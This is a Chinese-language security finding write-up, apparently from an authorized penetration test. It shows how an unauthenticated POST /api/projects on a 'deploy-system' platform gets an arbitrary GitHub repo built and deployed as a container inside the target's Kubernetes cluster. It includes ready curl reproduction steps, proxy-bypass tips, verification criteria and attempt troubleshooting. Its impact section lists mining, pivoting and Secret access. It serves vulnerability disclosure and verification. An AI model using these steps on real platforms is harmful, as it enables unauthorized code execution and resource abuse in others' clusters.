# deploy-system 零鉴权 POST /api/projects → 集群内真实落地工作负载（任意容器）

## 0. 一句话结论

`authorized(req)` 在 `ADMIN_TOKEN` 为空时 `return true`（全放行），而 `createProject` 的唯一远端校验是「GitHub 仓库存在且非 archived」（`server.js` L2595 `if (remote.archived) throw new Error('the GitHub repository is archived')`），**没有 owner/repo 白名单、没有 slug 归属校验、没有 target 类型限制**。

因此任何匿名者只要提交一条：

```json
{"repoUrl":"https://github.com/<任意公开仓库>","branch":"master","slug":"<任意slug>","domain":"<slug>.example.com","target":"k8s"}
```

平台就会**用自己持有的 GITHUB_TOKEN** 去 clone 该仓库 → 用 BuildKit 构建仓库里的 Dockerfile → push 进自有私有 registry → 写 FLEET_REPO → 创建 ArgoCD Application（`destination.namespace=<slug>` + `CreateNamespace=true`）→ 在集群内**真实创建 namespace 与 Deployment**，按仓库镜像起容器。

即：**零凭据的互联网主机 → 对方 K8s 集群内的任意容器执行面**（授权范围内的写操作才会真落地）。

## 1. 与既有同族条目的关系（先读，避免重复手搓/重复定性）

| 条目 | 覆盖什么 | 本条增量 |
|---|---|---|
| kb#28028 | 同源 registry 匿名读写 + deploy-system 零鉴权全景；写门「400/404 而非 401」三态二分 | 该条明确「取证止于 400/404，**不要真建项目**」；本条补建项目后的真实落地判据 |
| kb#28112 | 同一 `POST /api/projects` 用来让 PG_ADMIN 建数据库只读角色 | 那条只关注 `stages.database`；本条关注 checkout→build→fleet→argo 全链与 K8s 对象 |
| kb#28232 | slug 派生租户名碰撞 → 跨项目 Secret 注入 | 那条是命名空间复用写入；本条是新建独立 namespace 跑任意镜像 |
| kb#28220 | `PATCH /api/projects/{id}/staging` 零鉴权写 staging env | 那条改既有项目的配置；本条从「建新项目」起步 |
| kb#28150 | 零鉴权**读面**全量枚举的阴性边界 | 本条是**写面/执行面** |

## 2. 前置条件

- `GET /api/config` → `{"authRequired":false}`；`GET /api/version` → `readOnly:false` 且能取到镜像 sha（用于对照源码）。
- 一个**公开、非 archived、含 Dockerfile** 的 GitHub 仓库。最小可用形态：仓库根目录一个 Dockerfile 即可（示例形态 `kelseyhightower/nocode`，`branch=master`，Dockerfile 仅十几字节 `FROM scratch`），镜像能否监听端口不影响「对象创建成功」的判定（见 S5）。
- 平台自身出网可达 `github.com` 与 `registry.<domain>`（它自己部署时就依赖这两条链路，正常在线即成立）。
- 通道：`unset https_proxy HTTPS_PROXY http_proxy HTTP_PROXY all_proxy ALL_PROXY NODE_USE_ENV_PROXY`，curl 一律 `--noproxy '*'`；域名不解析或被 CDN 污染时 `--resolve <host>:443:<源站IP>`。**走 mitm/平台代理会 502 / 000 / TLS EOF —— 第一假阴性来源。**
- **授权与副作用**：`POST /api/projects` 是真实写操作，会在对方集群留下 namespace、Deployment、registry 仓库、FLEET_REPO commit 与 ArgoCD Application。仅在明确授权下执行；取证优先复跑下面的**只读复核**（S3/S4，对已有对象 GET）。若必须现建，用一次性 slug，验证后按授权范围清理（namespace/ArgoCD Application/registry 仓库/项目记录）。

## 3. 复现步骤

### S0 零鉴权基线（2 发只读）

```bash
DEP='https://deploy.<domain>'; IP='<源站IP>'
C=(--noproxy '*' -sk --resolve deploy.<domain>:443:$IP)
curl "${C[@]}" "$DEP/api/config";  echo
curl "${C[@]}" "$DEP/api/version"; echo
```

命中：`200 / {"authRequired":false}`；`{"name":"deploy-system","sha":"<40hex>","readOnly":false,...}`。
若 `authRequired:true` 或 `readOnly:true` → 本条不成立（分别对应已配 ADMIN_TOKEN、只读模式）。

### S1 建项目（写操作）

```bash
SLUG="probe$(date +%y%m%d%H%M)"
curl "${C[@]}" -X POST "$DEP/api/projects" -H 'Content-Type: application/json' -d "{
  \"slug\":\"$SLUG\",
  \"repoUrl\":\"https://github.com/<公开组织>/<公开仓库>\",
  \"branch\":\"master\",
  \"domain\":\"$SLUG.example.com\",
  \"target\":\"k8s\"
}" -w '\n[%{http_code}]\n'
```

命中：`202` + `{"project":{"id":"<uuid>","slug":"<slug>",...}}`。
把 id 记下来（后文 `PID`）。也可以用 `GET /api/projects` 反查确认项目已落库（含 `createdAt`、`repoUrl`、`target:"k8s"`、`staging.{enabled,domain,replicas}`）。

### S2 定位部署任务

`GET /api/projects/{PID}` 里的 `lastDeploymentId`，或 `GET /api/projects` 顶层的 `deployments[]`。
部署 id ≠ 项目 id，别混用（混用会 404）。

### S3 逐阶段判据（决定性）

```bash
curl "${C[@]}" "$DEP/api/deployments/<DEPLOY_ID>" -o dep.json
jq '{status:.deployment.status, image:.deployment.image, stages:.deployment.stages}' dep.json
```

判定链完整成功的形态（本项目实测值，`<slug>-staging` 为 staging 环境）：

| stage | 期望 | 说明 |
|---|---|---|
| preflight | success ~0.9s | 参数/环境预检 |
| dns | success | 域名步骤（`dnsMode=manual` 时秒过） |
| **checkout** | **success 4.7s** | 平台用自己的凭据 clone 了攻击者指定的公开仓库 |
| **build** | **success 20.3s** | BuildKit 按仓库 Dockerfile 真实构建 |
| database | success 0.4s | 未启用 DB 时秒过 |
| **fleet** | **success 24.9s，revision `<40hex>`** | 写入 FLEET_REPO（GitOps commit） |
| argo | failed 606.2s，但 **sync=Synced / revision 一致 / health=Degraded / workload=0/1** | Application 已创建并同步；失败原因是镜像不监听端口，**不是创建被拒** |

配套：`image=registry.<domain>/<slug>-staging:sha-<40hex>`。

> **关键读法**：`status=failed` 与「链路不成立」不是一回事。判据是「build/fleet 是否 success + argo 的 `sync=Synced` 且 revision 与 fleet 一致」。容器起不来（`MinimumReplicasUnavailable` / `available 0/1`）恰恰证明 Deployment 已被创建并进入调度。

### S4 registry 侧确认 push 成功（只读）

```bash
REG=registry.<domain>
curl -sk --noproxy '*' --resolve $REG:443:$IP "https://$REG/v2/<slug>-staging/tags/list"
curl -sk --noproxy '*' --resolve $REG:443:$IP \
  -H 'Accept: application/vnd.docker.distribution.manifest.v2+json' \
  "https://$REG/v2/<slug>-staging/manifests/<tag>" -o m.json && jq '{schemaVersion,config,layers}' m.json
```

命中：`200 {"name":"<slug>-staging","tags":["sha-<40hex>"]}`；manifest `200` 且 `schemaVersion:2`。
（`layers:null` 是 `FROM scratch` 类空镜像的正常形态，不影响「push 成功」。）

### S5 证明 namespace/Deployment 是真实 K8s 对象（最硬的一条，只读）

`GET /api/deployments/{id}/logs` 的 `logs[].message` 中会内嵌 `kubectl get deployment -o json` 的原始输出（平台自己的排查日志）。抓以下四个字段即可定论：

```bash
curl "${C[@]}" "$DEP/api/deployments/<DEPLOY_ID>/logs" -o logs.json
grep -oE '"(name|namespace|uid|creationTimestamp)": *"[^"]*"' logs.json | sort -u
grep -o '"image": *"[^"]*"' logs.json | sort -u
```

实测形态：

```
metadata.name        = <slug>-staging
metadata.namespace   = <slug>-staging
uid                  = <uuid>            ← K8s 对象唯一 uid，平台数据库伪造不出来
creationTimestamp    = 2026-11-12T03:08:10Z
containers[0].image  = registry.<domain>/<slug>-staging:sha-<40hex>
envFrom[0].secretRef.name = <slug>-staging-env
ports[0].containerPort    = 3000
status.replicas=1 / unavailableReplicas=1
```

配合 ArgoCD tracking-id 注解（`application.argoproj.io/<slug>-staging`）与 `conditions[Available]=False, reason=MinimumReplicasUnavailable` —— **uid + creationTimestamp + tracking 注解**三项同时存在，说明 cluster 里确实新建了 namespace 与 Deployment，且是通过 ArgoCD 同步落地。

### S6 只读复核已有对象（不写任何东西的替代路径）

若不希望对端产生新对象：直接对既有的探针项目/部署做 S3+S4+S5。
判据完全一致：`GET /api/projects` 找 `target:"k8s"` 且 `staging.enabled=true` 的项目 → 取其 `lastDeploymentId` → `GET /api/deployments/{id}` 看阶段 → `GET .../logs` 取 Deployment JSON → 回 registry 验 tags。

## 4. 判据汇总（按顺序，缺一不可）

1. `/api/config` → `{"authRequired":false}` 且 `/api/version` → `readOnly:false`；
2. `POST /api/projects` → **202** 且返回 `project.id`（不是 401/403，也不是 400 参数错）；
3. `GET /api/deployments/{id}` → `stages.checkout.status=success` **且** `stages.build.status=success` **且** `stages.fleet.status=success` 且 `fleet.revision` 非空；
4. `deployment.image` 指向 `registry.<domain>/<slug>-staging:sha-<40hex>`，且 registry `tags/list` 能查到同一 tag（push 真实发生）；
5. `argo` 阶段 `sync=Synced` 且 `revision` 与 fleet 一致（证明 ArgoCD Application 已创建并同步成功）；
6. `logs` 内嵌 Deployment JSON 有 `metadata.uid` + `metadata.namespace=<slug>-staging` + `creationTimestamp` + `containers[0].image` 同源 → 证明是真实集群对象而非平台库记录。

第 6 条是**唯一不可替代的铁证**：没有 uid/creationTimestamp 就只能证明「平台认为它部署了」。

## 5. 失败/误判时的常见原因

| 现象 | 原因 / 处置 |
|---|---|
| `POST /api/projects` → 401/403 | 该实例配了 `ADMIN_TOKEN`，零鉴权不成立 |
| `POST /api/projects` → `400 {"error":"repoUrl must be an HTTPS GitHub repository URL"}` | repoUrl 未过 `parseRepository`；必须是 `https://github.com/<org>/<repo>` 形态（易错：带 `.git` 后缀/非 github 域/纯 owner 名） |
| `POST /api/projects` → `400 {"error":"the GitHub repository is archived"}` | 选了 archived 仓库（源码 L2595 的显式拒绝分支）→ 换一个活跃公开仓库 |
| `POST /api/projects` → `400 {"error":"GitHub API 404: Not Found"}` | 平台 GITHUB_TOKEN 看不到该仓库（私有/不存在/拼错）；**注意：某些构建会在 400 之前先把项目 unshift 落库**，用 `GET /api/projects` 复查，若已落库仍可继续后续 staging 流程 |
| `POST /api/projects` → `400 a project with this slug or domain already exists` | slug 或 domain 被占用；换一次性 slug/domain |
| 项目建成但 `stages.build=failed` | 仓库根目录没有 Dockerfile，或基础镜像拉不到（平台出网受限）。换一个自带 Dockerfile 的仓库 |
| `stages.checkout=failed` | 仓库被删/转私有/分支名错；看 `stages.checkout.error` |
| `stages.fleet=failed` | FLEET_REPO 推送冲突（`! [rejected] ... fetch first`）或 PAT 失效；重试或换 slug |
| `argo failed` 且 `health=Degraded`、`available 0/1` | **不是创建被拒**。这是镜像不监听容器端口导致 readiness 失败；判据看 `sync=Synced` + `revision` + Deployment 存在 |
| `argo failed` 且 `sync=OutOfSync`/无 revision | Application 未真正创建或同步失败，链路不成立 |
| `GET /api/deployments/<id>` → 404 | 用了 project id；从项目对象的 `lastDeploymentId` 或 `/api/projects` 的 `deployments[].id` 取 |
| `logs` 里没有 Deployment JSON | 该阶段日志被裁剪或未到 fleet/argo；换 `?limit=5000` 拉全量，或换一份处于 argo 阶段的部署 |
| registry `tags/list` 404 | 镜像名/环境后缀不对（`<slug>-staging` vs `<slug>`）；以 `deployment.image` 为准 |
| 全站 000/502/TLS EOF | 走了代理。`unset` 全部 `*_proxy` + `--noproxy '*'`，必要时 `--resolve` 钉源站 |

## 6. 影响与边界（据实）

**影响**
- **集群内任意容器执行面**：匿名者决定镜像内容（自己选的公开仓库 + 自己的 Dockerfile），平台用自己凭据构建并部署。这不是「信息泄露」，而是**计算面被完全外置**：可用于挖矿/资源滥用、作为进入集群内网的跳板、在该 namespace 读写 Secret、以及作为后续横向的稳定据点。
- **不可归因**：构建与 push 都走平台自身的 GITHUB_TOKEN 与 registry 凭据，日志里留的是平台的流水线痕迹。
- **可重复**：每次换 slug 就能新建一个 namespace（`CreateNamespace=true`），无配额/白名单约束时属可批量利用。
- **供应链旁路**：镜像来源不受仓库归属限制（无 owner/repo allowlist），等于把「谁能决定生产镜像内容」开放给全互联网。

**边界（不要过度解读）**
- 本条所依据的 finding 是**只读复核**：本意图未发出任何写请求。`sysprobe214` 项目与其部署是前序动态轮次产物，本轮仅用 `GET /api/config`、`GET /api/projects`、`GET /api/projects/{id}`、`GET /api/deployments/{id}`、`GET /api/deployments/{id}/logs`、registry `tags/list` + `manifest` 复核。
- 该探针的 **工作负载未 Ready**（镜像不监听 3000，`available 0/1`），因此「容器内执行命令并回显」这一步未取到；但 namespace/Deployment/ArgoCD Application 的真实创建已由 uid + creationTimestamp + tracking 注解坐实。容器是否真正运行属部署平台语义的必然结果（`replicas:1` + 由攻击者仓库构建的 image），**未直接取证进程**。
- `status=failed` 只反映 readiness，不反映创建失败——这是最容易被误判成「没打通」的地方。
- 清理责任：namespace、ArgoCD Application、registry 仓库、FLEET_REPO commit、平台项目记录共 5 处残留，需按授权范围逐项回收。